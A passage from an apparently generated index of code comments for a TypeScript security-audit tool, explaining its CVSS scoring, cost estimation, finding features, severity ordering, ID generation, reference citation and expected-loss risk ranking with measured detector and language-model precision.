/** The qualitative scale, section 5. */
```

**Line 95** 

```
/**
 * Parse a vector string into its metrics.
 *
 * Tolerant about the prefix: NVD emits "CVSS:3.1/AV:N/...", some feeds emit
 * the metrics alone, and rejecting the second would discard real data for a
 * formatting difference.
 */
```

**Line 122** 

```
/**
 * Score a CVSS v3.x base vector.
 *
 * Returns null rather than a number when the vector is not one this can
 * score - missing metrics, or a v2 or v4 vector. A wrong score is worse than
 * no score here, because the caller has a documented fallback and no way to
 * tell a confident answer from a fabricated one.
 */
```

**Line 135** 

```
// v3.0 and v3.1 share this formula. v2 and v4 do not, and pretending
```

**Line 136** 

```
// otherwise would produce a plausible number that is simply not the score.
```

**Line 152** 

```
// Impact Sub-Score, then Impact. The Changed branch is the awkward one and
```

**Line 153** 

```
// it is transcribed rather than simplified, so it can be compared against
```

**Line 154** 

```
// the specification line by line.
```

**Line 163** 

```
// "If Impact <= 0 the Base Score is 0" - a vulnerability that affects
```

**Line 164** 

```
// nothing scores nothing, however easy it is to reach.
```

**Line 175** 

```
/** The five severities the report schema permits, from a CVSS band. */
```

**Line 187** 

```
// A CVSS 0.0 is a real rating and means "no impact", but this tool
```

**Line 188** 

```
// reports advisories somebody bothered to publish. Informational keeps
```

**Line 189** 

```
// it visible without claiming harm.
```

## src/lib/estimate.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * Token and cost estimation, shared by the server (which prices real usage and
 * enforces budgets) and the UI (which previews cost before spending anything).
 *
 * Both sides importing the same module is the point: an estimate the user acts
 * on and a limit the server enforces must not drift apart. The server still
 * charges budgets from the token counts the provider reports - these functions
 * are for deciding *before* a call, never for accounting after one.
 */
```

**Line 11** 

```
/**
 * Rough characters-per-token ratio. Real tokenizers vary by model and content
 * (code tokenizes denser than prose), so this is deliberately conservative -
 * an estimate that runs slightly high protects the budget, one that runs low
 * would let a batch overshoot.
 */
```

**Line 20** 

```
/** USD per million input tokens. */
```

**Line 22** 

```
/** USD per million output tokens. */
```

**Line 30** 

```
/**
 * Worst-case cost of auditing `chars` of input: the whole payload in, plus a
 * full-length report out. Worst case rather than typical, because it decides
 * whether a request is affordable - being wrong low means blowing the cap.
 */
```

**Line 46** 

```
/** Cost of usage that already happened, from provider-reported token counts. */
```

**Line 64** 

```
/**
 * Costs here are frequently below a cent, where "$0.00" reads as free and
 * invites running a batch that is not. Small amounts keep enough precision to
 * stay honest.
 */
```

## src/lib/features.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  L.7  FEATURES - turning a finding into numbers a model can learn from
 * ===========================================================================
 *
 *  WHAT THIS IS FOR
 *    Today every model finding is assigned the SAME probability of being
 *    real: 0.353, the Wilson lower bound of what the model scored across the
 *    whole corpus (L.5). That is honest and it is very blunt. It says a
 *    reported SQL injection in a Python web handler and a reported
 *    vulnerability in a README are equally likely to be true, which nobody
 *    believes.
 *
 *    The measured run says so plainly. Of 121 model findings, 53 were real
 *    and 68 were not, and the false ones were not spread evenly - they
 *    clustered on documentation and test files: SETUP.md, quickstart.md,
 *    build.bat, checkout-test.js, stripe-test.js, jwt-decode-util.ts.
 *
 *    THAT CLUSTERING IS A PATTERN, AND A PATTERN IS SOMETHING A MODEL CAN
 *    LEARN. This module turns a finding into the features that pattern would
 *    have to be expressed in.
 *
 *  ===========================================================================
 *  WHY THE FEATURES LIVE HERE AND NOT IN THE TRAINING SCRIPT
 *  ===========================================================================
 *    Training happens in Python, because XGBoost and SHAP are Python. Scoring
 *    happens here, in the request path, because the deployed application must
 *    not need a Python runtime.
 *
 *    That split has one classic failure mode, and it is severe:
 *    TRAINING/SERVING SKEW. If the training script computes "is this a test
 *    file" one way and the server computes it another, the model is served
 *    inputs it never saw, and the damage is silent - no error, just quietly
 *    wrong probabilities.
 *
 *    So the features are defined ONCE, here, and the training data is
 *    EXPORTED from this function rather than recomputed in Python. The Python
 *    side never parses a finding; it reads the numbers this produced.
 *
 *  ===========================================================================
 *  WHY THESE FEATURES AND NOT AN EMBEDDING
 *  ===========================================================================
 *    An embedding of the finding text would very likely predict better. It
 *    would also be unexplainable, and this project has already refused that
 *    trade once, in 6.9, when it chose a deterministic rule filter over
 *    vector retrieval.
 *
 *    The same argument applies with more force here, because this score
 *    decides what a reviewer reads first. "Cosine distance 0.71" is not an
 *    answer to "why is this at the top". A named feature with a SHAP value
 *    is: "reported in a file whose name contains 'test', which historically
 *    made a finding 3x less likely to be real".
 *
 *    Every feature below is one a person can check by looking at the file.
 *
 *  EDIT THIS FILE WHEN
 *    - a new signal becomes available (add it, then RETRAIN - an unused
 *      feature is harmless, a feature the model never saw is not)
 *    - never, to make a particular finding rank higher. That is what the
 *      training data is for.
 */
```

**Line 64** 

```
/**
 * The feature vector, named.
 *
 * Order matters and is fixed by FEATURE_NAMES below, because the model is a
 * plain array of numbers on the Python side and a mismatch would silently
 * feed the wrong value to the wrong split.
 */
```

**Line 72** 

```
/** Severity as its geometric impact weight (L.5), logged to keep it tame. */
```

**Line 74** 

```
/** 1 when the detector proved it mechanically, 0 when it is an opinion. */
```

**Line 76** 

```
/** 1 when a deterministic detector produced it. */
```

**Line 79** 

```
/** 1 when the finding carries a CWE at all. A vague finding often has none. */
```

**Line 81** 

```
/** 1 when it points at specific lines rather than the file in general. */
```

**Line 83** 

```
/** 1 when it quotes the offending code. */
```

**Line 86** 

```
/** Characters of quoted code, logged. Long quotes tend to be vaguer. */
```

**Line 88** 

```
/** Characters of the finding text, logged. */
```

**Line 91** 

```
// --- what KIND of file it is -------------------------------------------
```

**Line 92** 

```
// The strongest observed signal in the measured run. The model reports
```

**Line 93** 

```
// vulnerabilities in prose and in test fixtures, and those are the reports
```

**Line 94** 

```
// most often wrong.
```

**Line 95** 

```
/** Documentation: .md, .txt, .rst. */
```

**Line 97** 

```
/** Test or fixture code. */
```

**Line 99** 

```
/** Configuration and build description rather than executable logic. */
```

**Line 101** 

```
/** Vendored, generated or minified. */
```

**Line 103** 

```
/** Paths where security decisions genuinely concentrate. */
```

**Line 106** 

```
// --- what the finding is ABOUT -----------------------------------------
```

**Line 107** 

```
/** 1 when the CWE is in the injection family, which the model over-reports. */
```

**Line 109** 

```
/** 1 when it concerns a credential. */
```

**Line 111** 

```
/** 1 when it concerns cryptography. */
```

**Line 114** 

```
/**
   * How many findings the model reported in this same file.
   *
   * A model that finds one thing in a file is making a claim. A model that
   * finds seven is often pattern-matching on the topic of the file rather
   * than on its behaviour, and the measured run showed exactly that on
   * SETUP.md and legacy-config.php, which drew four each.
   */
```

**Line 125** 

```
/** Fixed order. The Python side indexes by position. */
```

**Line 155** 

```
/** CWEs the model reaches for most readily, from the measured run. */
```

**Line 160** 

```
/** log1p, so a 40,000 character quote does not dwarf every other feature. */
```

**Line 164** 

```
/** The file the finding was reported in, if known. */
```

**Line 166** 

```
/** Total findings reported in that same file by the same run. */
```

**Line 190** 

```
// Anchored on the basename where possible, so a repository that happens
```

**Line 191** 

```
// to live under /docs does not mark every file as documentation.
```

**Line 210** 

```
/** The vector, in FEATURE_NAMES order. */
```

## src/lib/gravity.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  GRAVITY - severity, and the ordering a security tool cannot get wrong
 * ===========================================================================
 *
 *  THE BUG THIS FILE EXISTS TO PREVENT
 *    Sort findings by the severity WORD and the result is alphabetical:
 *
 *        CRITICAL, HIGH, INFO, LOW, MEDIUM
 *
 *    INFO above MEDIUM. LOW above MEDIUM. The most dangerous findings buried
 *    under harmless ones, silently, because the sort did not fail - it did
 *    exactly what it was asked, having been asked the wrong question.
 *
 *    The database already solved this: weakness.gravity_order stores 0 for
 *    CRITICAL through 4 for INFO, with a CHECK constraint keeping the number
 *    and the word from disagreeing. This is the same mapping on the client,
 *    so both halves of the system rank things identically.
 *
 *  WHY THE COLOURS LIVE HERE TOO
 *    A severity's colour is part of what a severity IS. Scattering the
 *    mapping across components is how CRITICAL ends up amber on one screen
 *    and red on another, and nobody notices until a demo.
 */
```

**Line 29** 

```
/** 0 is worst. Matches weakness.gravity_order exactly. */
```

**Line 32** 

```
// Unknown maps to INFO, never to 0. Guessing high would let a malformed
```

**Line 33** 

```
// model response push itself to the top of every report.
```

**Line 44** 

```
/** Tailwind classes per severity, defined once. */
```

**Line 81** 

```
/**
 * Findings, worst first by the severity WORD.
 *
 * SUPERSEDED BY byRisk() IN src/lib/risk.ts, AND KEPT DELIBERATELY.
 *   The report panel ranked this way until phase 10. It cannot answer "which
 *   of these four CRITICALs first", and it treats a mechanically verified
 *   credential and a language model's opinion as equal when both carry the
 *   same label.
 *
 *   It stays exported so a test can rank the same findings both ways and show
 *   the orders differ. A claim that one ranking beats another is worth more
 *   when the loser is present and losing - the same reason allocateGreedy()
 *   is still in the codebase.
 *
 * Stable: equal severities keep their given order.
 */
```

**Line 103** 

```
/** How many of each, for a proportional bar. */
```

## src/lib/id.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  ID GENERATION - one that works in every browser
 * ===========================================================================
 *
 *  THE BUG THIS EXISTS FOR
 *    The app called `crypto.randomUUID()` directly, inside a useState
 *    initializer. In Safari that threw, React unmounted the whole tree, and
 *    the user got a BLANK WHITE PAGE. In Chrome it worked perfectly. Same
 *    code, same server, same bundle.
 *
 *  WHY SAFARI AND NOT CHROME
 *    `crypto.randomUUID` has two requirements, and Safari is stricter on both:
 *
 *      1. Safari 15.4 or newer (March 2022).
 *      2. A SECURE CONTEXT. Chrome always treats http://localhost as secure.
 *         Safari does not do so reliably, so the whole `crypto` surface can be
 *         missing on exactly the URL a developer tests against.
 *
 *    That combination makes it a perfect trap: it works on the machine of
 *    whoever wrote it, and fails for someone else with no error anyone can see
 *    without opening a console.
 *
 *  THE RULE WORTH TAKING FROM THIS
 *    A throw during render is not a broken feature - it is a broken PAGE.
 *    React unmounts everything rather than showing a partial tree. So anything
 *    called during render must either be guaranteed to exist or be guarded.
 *    "Guaranteed" means guaranteed in the oldest browser you support, not in
 *    the one on your desk.
 *
 *  ON STRENGTH
 *    These ids are local grouping keys - a session id, a history row id. They
 *    are never secrets, tokens, or anything an attacker gains by guessing. The
 *    strongest source available is used, but the final fallback is deliberately
 *    allowed to be weak rather than letting the page die.
 */
```

**Line 38** 

```
/** A v4-shaped unique id, using the best source this browser actually has. */
```

**Line 42** 

```
// 1. The good path, where it exists.
```

**Line 47** 

```
// Present but refusing (some hardened / non-secure contexts do this).
```

**Line 51** 

```
// 2. Still cryptographically strong, and far more widely available -
```

**Line 52** 

```
//    getRandomValues predates randomUUID by about a decade.
```

**Line 56** 

```
// version 4
```

**Line 57** 

```
// variant 10xx
```

**Line 64** 

```
// Fall through rather than take the page down.
```

**Line 68** 

```
// 3. Last resort. Not strong - but see "On strength" above, and a weak id
```

**Line 69** 

```
//    beats a blank page.
```

## src/lib/references.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  L.8  REFERENCES - where a finding's remediation comes from
 * ===========================================================================
 *
 *  THE PROBLEM THIS FIXES
 *    The report already looked sourced. Every finding carried a CWE,
 *    rendered as a link to cwe.mitre.org, and it was reasonable to read that
 *    as "this is where the fix came from".
 *
 *    It was not. That link is generated from the CWE string for the reader's
 *    convenience and nothing has ever read from it. CWE is a TAXONOMY: it
 *    names and classifies a weakness. It does not tell anybody what to
 *    change.
 *
 *    The remediation actually came from two places, neither cited: the
 *    twenty `fix` fields in rules/corpus.json, and whatever the model
 *    recalled from training. A tool that tells a developer to rewrite their
 *    authentication code should be able to say on whose authority.
 *
 *  WHAT THIS MODULE DOES
 *    Maps a finding's CWE to the references of any rule covering that CWE,
 *    so the report can show them next to the advice.
 *
 *    ONE SOURCE OF TRUTH. The corpus already exists and is already
 *    maintained; a second table of citations would drift from it. So this
 *    indexes the corpus rather than restating it.
 *
 *  WHAT THIS DELIBERATELY CANNOT DO
 *    It cannot cite a finding the corpus does not cover. A model finding
 *    with a CWE no rule mentions gets no references, and the interface says
 *    so rather than substituting a CWE link and letting it look sourced.
 *    That honest gap is the point: it shows exactly how much of the output
 *    rests on the model alone.
 *
 *  EDIT THIS FILE WHEN
 *    - a finding gains a better key than its CWE to cite against
 */
```

**Line 43** 

```
/**
 * The CWE catalogue page for a weakness id.
 *
 * Lives here rather than inline in the report component, where it was, so
 * that `npm run refs` can check these pages too. A URL built in a JSX
 * attribute is a URL no checker can see.
 */
```

**Line 57** 

```
/** Rules, in the shape this module needs. Kept minimal so tests can build one. */
```

**Line 64** 

```
/**
 * Every reference for a CWE, deduplicated by URL.
 *
 * More than one rule can share a CWE, and several share a cheat sheet, so
 * both directions need collapsing or a reader gets the same link three
 * times under one finding.
 */
```

## src/lib/risk.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  L.5  RISK - ordering findings by expected loss
 * ===========================================================================
 *
 *  THE PROBLEM
 *    Findings are currently ordered by severity word, through gravity_order.
 *    That is right as far as it goes and it cannot answer the question a
 *    reviewer actually has, which is what to fix FIRST when several things
 *    are CRITICAL.
 *
 *    Worse, it treats two claims as equal when they are not:
 *
 *      a committed AWS key, matched against a published issuer prefix
 *      a possible SQL injection, in the opinion of a language model
 *
 *    Both may be labelled CRITICAL. One is a fact; the other is a guess from
 *    a system measured at 43.8% precision, lower bound 35.3% (L.4).
 *    Sorting them together says they deserve the same attention.
 *
 *  ===========================================================================
 *  THE MODEL
 *  ===========================================================================
 *    Expected loss, the standard decision-theoretic quantity:
 *
 *        E[loss] = P(the finding is real) * loss if it is real
 *
 *    Written out:
 *
 *        risk(f) = P(real | detector) * impact(severity) * exposure(f)
 *
 *    Each factor is estimated separately because each is knowable
 *    separately, and combining them multiplicatively is what makes the
 *    result an expectation rather than a weighted opinion.
 *
 *  ---------------------------------------------------------------------------
 *  1. P(real | detector) - MEASURED, NOT ASSERTED
 *  ---------------------------------------------------------------------------
 *    This is where the evaluation harness pays for itself. Rather than
 *    inventing a confidence for each detector, the number comes from what
 *    each one was observed to do on the labelled corpus, taken as the WILSON
 *    LOWER BOUND rather than the raw rate.
 *
 *    The lower bound matters. A detector with one lucky correct answer has a
 *    raw precision of 1.0, identical to one with a hundred. The lower bound
 *    separates them - 0.21 against 0.96 - so a detector earns its ranking as
 *    evidence accumulates instead of claiming it on a single observation.
 *    This is the same construction used to rank items by rating when some
 *    have very few votes.
 *
 *    Optimism is the dangerous direction here: over-ranking a finding costs
 *    a reviewer's attention, and attention spent on noise is what gets a
 *    tool switched off.
 *
 *  ---------------------------------------------------------------------------
 *  2. impact(severity) - GEOMETRIC, NOT LINEAR
 *  ---------------------------------------------------------------------------
 *    Impact roughly quadruples per severity step:
 *
 *        INFO 1    LOW 4    MEDIUM 16    HIGH 64    CRITICAL 256
 *
 *    A linear 1..5 scale would let five MEDIUM findings outweigh one
 *    CRITICAL, which is the wrong answer: remote code execution is not five
 *    verbose error messages. Severity is a rough log scale of consequence
 *    already, so the numeric scale should be exponential to match. CVSS
 *    makes the same choice in its own way.
 *
 *    The base of 4 is a judgement, and it is the one dial in this file worth
 *    arguing about. It is stated rather than buried so that it can be.
 *
 *  ---------------------------------------------------------------------------
 *  3. exposure(f) - REACHABILITY, CRUDELY
 *  ---------------------------------------------------------------------------
 *    A vulnerability nobody can reach is worth less than the same
 *    vulnerability on a public route. Proper reachability needs a call graph
 *    and taint analysis, which this project does not have and does not claim.
 *
 *    So this is a small set of honest multipliers from evidence already in
 *    hand, each within a factor of two of 1.0. It nudges an ordering; it does
 *    not invent a reachability analysis. Anything stronger would be a
 *    confident number with nothing behind it, which is the failure mode this
 *    whole file exists to correct.
 *
 *  ===========================================================================
 *  RANKING AND BLOCKING ARE DIFFERENT DECISIONS
 *  ===========================================================================
 *    This section exists because the arithmetic contradicted a claim made in
 *    prose, and the arithmetic was right.
 *
 *    The expectation was that a 'certain' HIGH would outrank a 'probable'
 *    CRITICAL, reproducing the rule in 6.7 that only a certain finding may
 *    fail a commit status. At seven observations it did not:
 *
 *        certain HIGH        P 0.646 x impact  64  =  41.3
 *        probable CRITICAL   P 0.210 x impact 256  =  53.8
 *
 *    Impact quadruples per severity step, so certainty had to be more than
 *    4x stronger to overcome one step, and at 7/7 it was about 3x.
 *
 *    AND THAT ORDERING WAS CORRECT FOR THAT EVIDENCE. A one-in-five chance
 *    of something catastrophic deserves a reviewer's attention before a
 *    two-in-three chance of something merely serious. That is what an
 *    expectation means, and refusing it would be refusing decision theory
 *    because it disagreed with a guess.
 *
 *    THE CORPUS THEN GREW TO 100 CASES AND THE ORDER CROSSED OVER:
 *
 *        certain HIGH        P 0.904 x impact  64  =  57.9
 *        probable CRITICAL   P 0.210 x impact 256  =  53.8
 *
 *    No constant was touched. 0.904/0.210 is 4.3x, which clears the 4x a
 *    severity step costs. A detector is meant to earn its ranking as
 *    evidence accumulates, and this is what earning it looks like. Both
 *    orderings were right for the evidence available at the time, which is
 *    the property that makes the score worth computing at all.
 *
 *    THEN THE AUDIT MODEL CHANGED AND IT CROSSED BACK:
 *
 *        probable CRITICAL   P 0.250 x impact 256  =  64.1
 *        certain HIGH        P 0.904 x impact  64  =  57.8
 *
 *    Again no constant was touched. deepseek-v4-pro measured 50 of 97 where
 *    qwen-plus measured 53 of 121, so the model's lower bound rose from
 *    0.353 to 0.417 and a probable finding's 0.6 discount lands at 0.250,
 *    just past the 0.23 the old test named as the flip point.
 *
 *    THIS ONE DESERVES MORE SUSPICION THAN THE LAST, and the file should say
 *    so. The corpus growing from 25 to 100 cases was more evidence about the
 *    same detector. This is a different detector on a sample that cannot be
 *    told apart from the old one: the two precision intervals overlap. The
 *    ordering therefore moved on a difference that was not demonstrated.
 *
 *    IT IS STILL THE RIGHT CONSTANT. The alternative is to keep scoring with
 *    a reliability measured on a model that is no longer in the request
 *    path, which is not caution, just a stale number. What follows from the
 *    overlap is that this ordering is provisional and should be expected to
 *    move again, not that the ranking should be pinned to the reading that
 *    feels better.
 *
 *    THE DISTINCTION BELOW SURVIVES BOTH REVERSALS, which is the point: it
 *    was never about which one won.
 *
 *    What the contradiction actually exposed is that two different questions
 *    had been run together:
 *
 *      WHAT DO I READ FIRST?   Maximise expected loss. Being wrong costs a
 *                              few seconds of the reader's time, so a
 *                              low-probability catastrophe is worth surfacing.
 *
 *      WHAT MAY BLOCK A MERGE? An evidence threshold, NOT an expectation.
 *                              Being wrong costs somebody else their
 *                              afternoon and costs the tool its credibility.
 *                              A 21% guess must not stop a build however
 *                              large the stake, because the cost of the
 *                              error falls on a person who did not choose to
 *                              take the risk.
 *
 *    Expected loss is symmetric about who pays. Blocking is not. So blocking
 *    gets its own rule in blocksMerge() below, rather than being derived from
 *    a score that was never measuring the right thing.
 *
 *  EDIT THIS FILE WHEN
 *    - the evaluation produces new per-detector counts (DETECTOR_EVIDENCE)
 *    - a new exposure signal becomes available
 */
```

**Line 170** 

```
/**
 * What each detector was observed to do on the labelled corpus.
 *
 * THESE ARE OBSERVATIONS, NOT SETTINGS. Update them from `npm run evaluate`;
 * do not tune them to produce a preferred ordering, because the whole value
 * of the number is that it was measured rather than chosen.
 *
 * Every detector now has an entry. The model's took a paid 100-file run
 * against a provider to obtain, which is the whole reason the placeholder was
 * set below a coin flip rather than at something plausible: the only way to
 * move it was to measure it.
 */
```

**Line 186** 

```
// 36 of 36 on the 100-case corpus in eval/. Lower bound 0.904, not 1.0.
```

**Line 187** 

```
//
```

**Line 188** 

```
//   Was 7 of 7, lower bound 0.646. The detector did not improve between
```

**Line 189** 

```
//   those two lines - the evidence did, and this constant is where that
```

**Line 190** 

```
//   shows up. A secret finding now outranks more of what it is compared
```

**Line 191** 

```
//   against, and it earned that by being measured more times rather than
```

**Line 192** 

```
//   by anybody raising a number.
```

**Line 194** 

```
// Verified against a mock speaking the OSV wire format, not yet against a
```

**Line 195** 

```
// labelled corpus, so it claims the same evidence as one confirmed case.
```

**Line 197** (kept in code)

```
// NETWORK SCANNERS (3.14), AND THE HUMILITY IS THE POINT.
```

**Line 198** (kept in code)

```
//
```

**Line 199** (kept in code)

```
//   An open port is mechanically observed - a TCP handshake completed - so
```

**Line 200** (kept in code)

```
//   the instinct is to rate it as highly as the secret detector. It is not
```

**Line 201** (kept in code)

```
//   rated that way, because reliability here is measured on the same scale
```

**Line 202** (kept in code)

```
//   as everything else: against a labelled corpus, which this detector has
```

**Line 203** (kept in code)

```
//   never been run against. There is no corpus of hosts with known-correct
```

**Line 204** (kept in code)

```
//   answers, and building one is real work rather than an afternoon.
```

**Line 205** (kept in code)

```
//
```

**Line 206** (kept in code)

```
//   So it claims one confirmed case, a lower bound of 0.207, exactly like
```

**Line 207** (kept in code)

```
//   the dependency detector did before OSV was measured. A scanner finding
```

**Line 208** (kept in code)

```
//   therefore starts BELOW a measured model finding, which is the right
```

**Line 209** (kept in code)

```
//   default for something whose accuracy nobody has established.
```

**Line 210** (kept in code)

```
//
```

**Line 211** (kept in code)

```
//   RESUME(scanner-evidence) BLOCKED
```

**Line 212** (kept in code)

```
//     Needs a corpus of hosts with known open ports - a handful of
```

**Line 213** (kept in code)

```
//     containers with fixed services would do it, and would make this
```

**Line 214** (kept in code)

```
//     number real. Until then it is a placeholder that only measurement
```

**Line 215** (kept in code)

```
//     can raise.
```

**Line 217** (kept in code)

```
// THE HOST DETECTOR (3.17), NOW MEASURED.
```

**Line 218** (kept in code)

```
//
```

**Line 219** (kept in code)

```
//   Its observations are the most mechanical in the product - a file mode, a
```

**Line 220** (kept in code)

```
//   row in the kernel's listen table, a line in sshd_config - but "mechanical"
```

**Line 221** (kept in code)

```
//   is not "reliable" until it is measured, and the placeholder here (1 of 1,
```

**Line 222** (kept in code)

```
//   lower bound 0.207) said exactly that. It is measured now.
```

**Line 223** (kept in code)

```
//
```

**Line 224** (kept in code)

```
//   MEASURED: 17 of 17 on the 16-case host corpus (eval/host-corpus.json),
```

**Line 225** (kept in code)

```
//   Wilson lower bound 0.816. The corpus answer key is anchored to the CIS
```

**Line 226** (kept in code)

```
//   Benchmark for Linux, not to this project's opinion, and half its cases
```

**Line 227** (kept in code)

```
//   are CLEAN (a per-user Match block, loopback-only services, SSH on 22, the
```

**Line 228** (kept in code)

```
//   standard 0640 /etc/shadow) so the number reflects staying quiet as much
```

**Line 229** (kept in code)

```
//   as flagging. It is a synthetic corpus, so the bound is honest-but-modest
```

**Line 230** (kept in code)

```
//   and rises when the corpus grows or real captured hosts are added.
```

**Line 231** (kept in code)

```
//
```

**Line 232** (kept in code)

```
//   THE CORPUS ALREADY PAID FOR ITSELF: it caught a false positive on the
```

**Line 233** (kept in code)

```
//   CIS-compliant 0640 /etc/shadow mode, which 3.17 was fixed to stop
```

**Line 234** (kept in code)

```
//   flagging. That is the eval loop working - measure, find the flaw, fix it.
```

**Line 235** (kept in code)

```
//
```

**Line 236** (kept in code)

```
//   RESUME(host-evidence) KNOWN
```

**Line 237** (kept in code)

```
//     The corpus is synthetic (CIS-anchored HostFacts, not live machines) and
```

**Line 238** (kept in code)

```
//     small, so the lower bound is conservative. Grow it, or add real
```

**Line 239** (kept in code)

```
//     captured HostFacts from an audited machine, and re-run `npm run
```

**Line 240** (kept in code)

```
//     evaluate` to raise it. Do not hand-edit the counts - a test pins them
```

**Line 241** (kept in code)

```
//     to the corpus.
```

**Line 243** (kept in code)

```
//
```

**Line 244** (kept in code)

```
//
```

**Line 245** (kept in code)

```
//  RESUME(model-evidence) KNOWN
```

**Line 246** (kept in code)

```
//    Measured, and the measurement is one sample of one model. Re-measure
```

**Line 247** (kept in code)

```
//    after any change to the prompt, the rule pack or the model, with
```

**Line 248** (kept in code)

```
//    `npm run evaluate -- --model`, and replace both numbers below. Do not
```

**Line 249** (kept in code)

```
//    nudge them by hand - the value of the figure is that it was observed.
```

**Line 250** (kept in code)

```
//
```

**Line 251** (kept in code)

```
//    Changing it moves the ranking, and this replacement moved it. See the
```

**Line 252** (kept in code)

```
//    crossover note in the file header and the test that pins it.
```

**Line 253** (kept in code)

```
//
```

**Line 254** (kept in code)

```
// MEASURED: 50 of 97 on the 100-case corpus, deepseek-v4-pro with the rule
```

**Line 255** (kept in code)

```
// pack on. Precision 0.515, 95% CI 0.417 to 0.612. Wilson lower bound
```

**Line 256** (kept in code)

```
// 0.417. Recall 50 of 53, 0.943, 95% CI 0.846 to 0.981.
```

**Line 257** (kept in code)

```
//
```

**Line 258** (kept in code)

```
//   WHY THIS IS DEEPSEEK AND NOT QWEN. The constant has to describe the
```

**Line 259** (kept in code)

```
//   detector that is actually running, and AUDIT_MODEL is deepseek-v4-pro.
```

**Line 260** (kept in code)

```
//   A reliability measured on a model no longer in the path is not a
```

**Line 261** (kept in code)

```
//   pessimistic estimate, it is a wrong one.
```

**Line 262** (kept in code)

```
//
```

**Line 263** (kept in code)

```
//   THE PREVIOUS MEASUREMENT, AND WHY IT IS NOT A "BEFORE" IN AN
```

**Line 264** (kept in code)

```
//   IMPROVEMENT STORY:
```

**Line 265** (kept in code)

```
//
```

**Line 266** (kept in code)

```
//       qwen-plus        43.8%   95% CI [35.3, 52.7]   n=121
```

**Line 267** (kept in code)

```
//       deepseek-v4-pro  51.5%   95% CI [41.7, 61.2]   n=97
```

**Line 268** (kept in code)

```
//
```

**Line 269** (kept in code)

```
//   THE INTERVALS OVERLAP, and each contains the other's point estimate.
```

**Line 270** (kept in code)

```
//   The samples cannot distinguish the two models. DeepSeek scored higher;
```

**Line 271** (kept in code)

```
//   that is all this supports. Anything stronger would be reading a
```

**Line 272** (kept in code)

```
//   7.7-point gap as a result when the arithmetic says it is noise.
```

**Line 273** (kept in code)

```
//
```

**Line 274** (kept in code)

```
//   n IS 97 AND NOT 121 BECAUSE THE SAMPLE IS SMALLER, NOT BECAUSE THE
```

**Line 275** (kept in code)

```
//   MODEL REPORTED LESS. deepseek-v4-pro refuses forced tool calls, so it
```

**Line 276** (kept in code)

```
//   runs in JSON mode (6.5), which is a weaker guarantee than a schema the
```

**Line 277** (kept in code)

```
//   provider enforces. 5 of 100 files came back unparseable and are
```

**Line 278** (kept in code)

```
//   excluded from the denominator. qwen-plus, with the forced schema, had
```

**Line 279** (kept in code)

```
//   no shape failures. That is the cost of the switch, and it is paid for
```

**Line 280** (kept in code)

```
//   a precision gain that cannot be demonstrated.
```

**Line 281** (kept in code)

```
//
```

**Line 282** (kept in code)

```
//   The shape of the result is unchanged and matters more than the figure.
```

**Line 283** (kept in code)

```
//   Recall is 0.943 and precision is 0.515: the model finds nearly
```

**Line 284** (kept in code)

```
//   everything and is wrong about as often as it is right when it speaks.
```

**Line 285** (kept in code)

```
//   That is precisely the over-reporting the rule pack exists to correct,
```

**Line 286** (kept in code)

```
//   and precisely why blocksMerge() refuses to let a model finding fail a
```

**Line 287** (kept in code)

```
//   build.
```

**Line 291** 

```
/**
 * The probability assigned when a detector has no measurements.
 *
 * Deliberately below a coin flip. An unmeasured detector should not outrank
 * a measured one, and the way to change this number is to measure, not to
 * raise it.
 */
```

**Line 300** 

```
/**
 * A ceiling, so nothing is ever treated as certain.
 *
 * No finite sample supports a probability of 1, and a 1 propagates through
 * the product as certainty. Even a perfectly performing detector with
 * thousands of observations tops out here.
 */
```

**Line 318** 

```
/**
 * P(real), combining what the detector claims with what it has earned.
 *
 * A 'certain' finding is mechanically verifiable - a published issuer prefix,
 * a lockfile version inside an advisory's affected range - so its
 * probability is its measured reliability directly.
 *
 * A 'probable' finding is an opinion, so it is discounted. The 0.6 factor is
 * a judgement and is stated as one; what it encodes is that a detector
 * guessing is meaningfully less reliable than the same detector matching a
 * pattern it can prove.
 */
```

**Line 338** 

```
/** Impact, quadrupling per severity step. See the note above on why. */
```

**Line 349** 

```
// An unrecognised severity is treated as INFO, never as CRITICAL. A
```

**Line 350** 

```
// malformed response must not be able to push itself to the top of a
```

**Line 351** 

```
// report - the same reasoning as gravityOrder in 2.5.
```

**Line 356** 

```
/** The change under review introduced or touched this line. */
```

**Line 358** 

```
/** The file sits on a request-handling path. */
```

**Line 360** 

```
/** The file is a test or a fixture. */
```

**Line 362** 

```
/**
   * On CISA's Known Exploited Vulnerabilities catalogue (3.11).
   *
   * Read off the finding rather than passed in by the caller, since it is a
   * property of the vulnerability and not of where it was found.
   */
```

**Line 370** 

```
/**
   * Another detector independently agreed with this finding (L.6, Phase 11).
   *
   * "same-input" - both read the same artifact (weaker, they can be wrong
   * together); "different-input" - one on the machine, one over the network
   * (stronger). Absent when nothing independent agreed, which is the common
   * case. Computed across a whole finding set by corroborate.ts, not read off
   * one finding, because agreement is a relationship between two.
   */
```

**Line 382** 

```
/**
 * A multiplier on impact, from evidence already in hand.
 *
 * Every factor stays within a factor of two of 1.0. This nudges an ordering;
 * it does not claim to know reachability.
 */
```

**Line 391** 

```
// Somebody is looking at this right now and can fix it before it merges.
```

**Line 394** 

```
// Reachable by a request means reachable by a stranger.
```

**Line 397** 

```
// Test code is real code and can leak a real credential, so this is a
```

**Line 398** 

```
// discount rather than a dismissal.
```

**Line 401** 

```
// ACTIVELY EXPLOITED, PER CISA.
```

**Line 402** 

```
//
```

**Line 403** 

```
//   This is the only factor here that is not a guess about reachability.
```

**Line 404** 

```
//   The others are heuristics from a file path; this one is a government
```

**Line 405** 

```
//   agency stating that attacks using this vulnerability have been
```

**Line 406** 

```
//   observed, with a remediation deadline attached for federal agencies.
```

**Line 407** 

```
//
```

**Line 408** 

```
//   2.0 rather than something larger, and this is the deliberate part:
```

**Line 409** 

```
//   exposure is a MULTIPLIER ON IMPACT, and impact already quadruples per
```

**Line 410** 

```
//   severity step. Letting exposure move a finding more than one severity
```

**Line 411** 

```
//   step would mean the catalogue silently outranking the severity scale.
```

**Line 412** 

```
//   Doubling lifts a KEV finding above its equals and above nothing else.
```

**Line 413** 

```
//
```

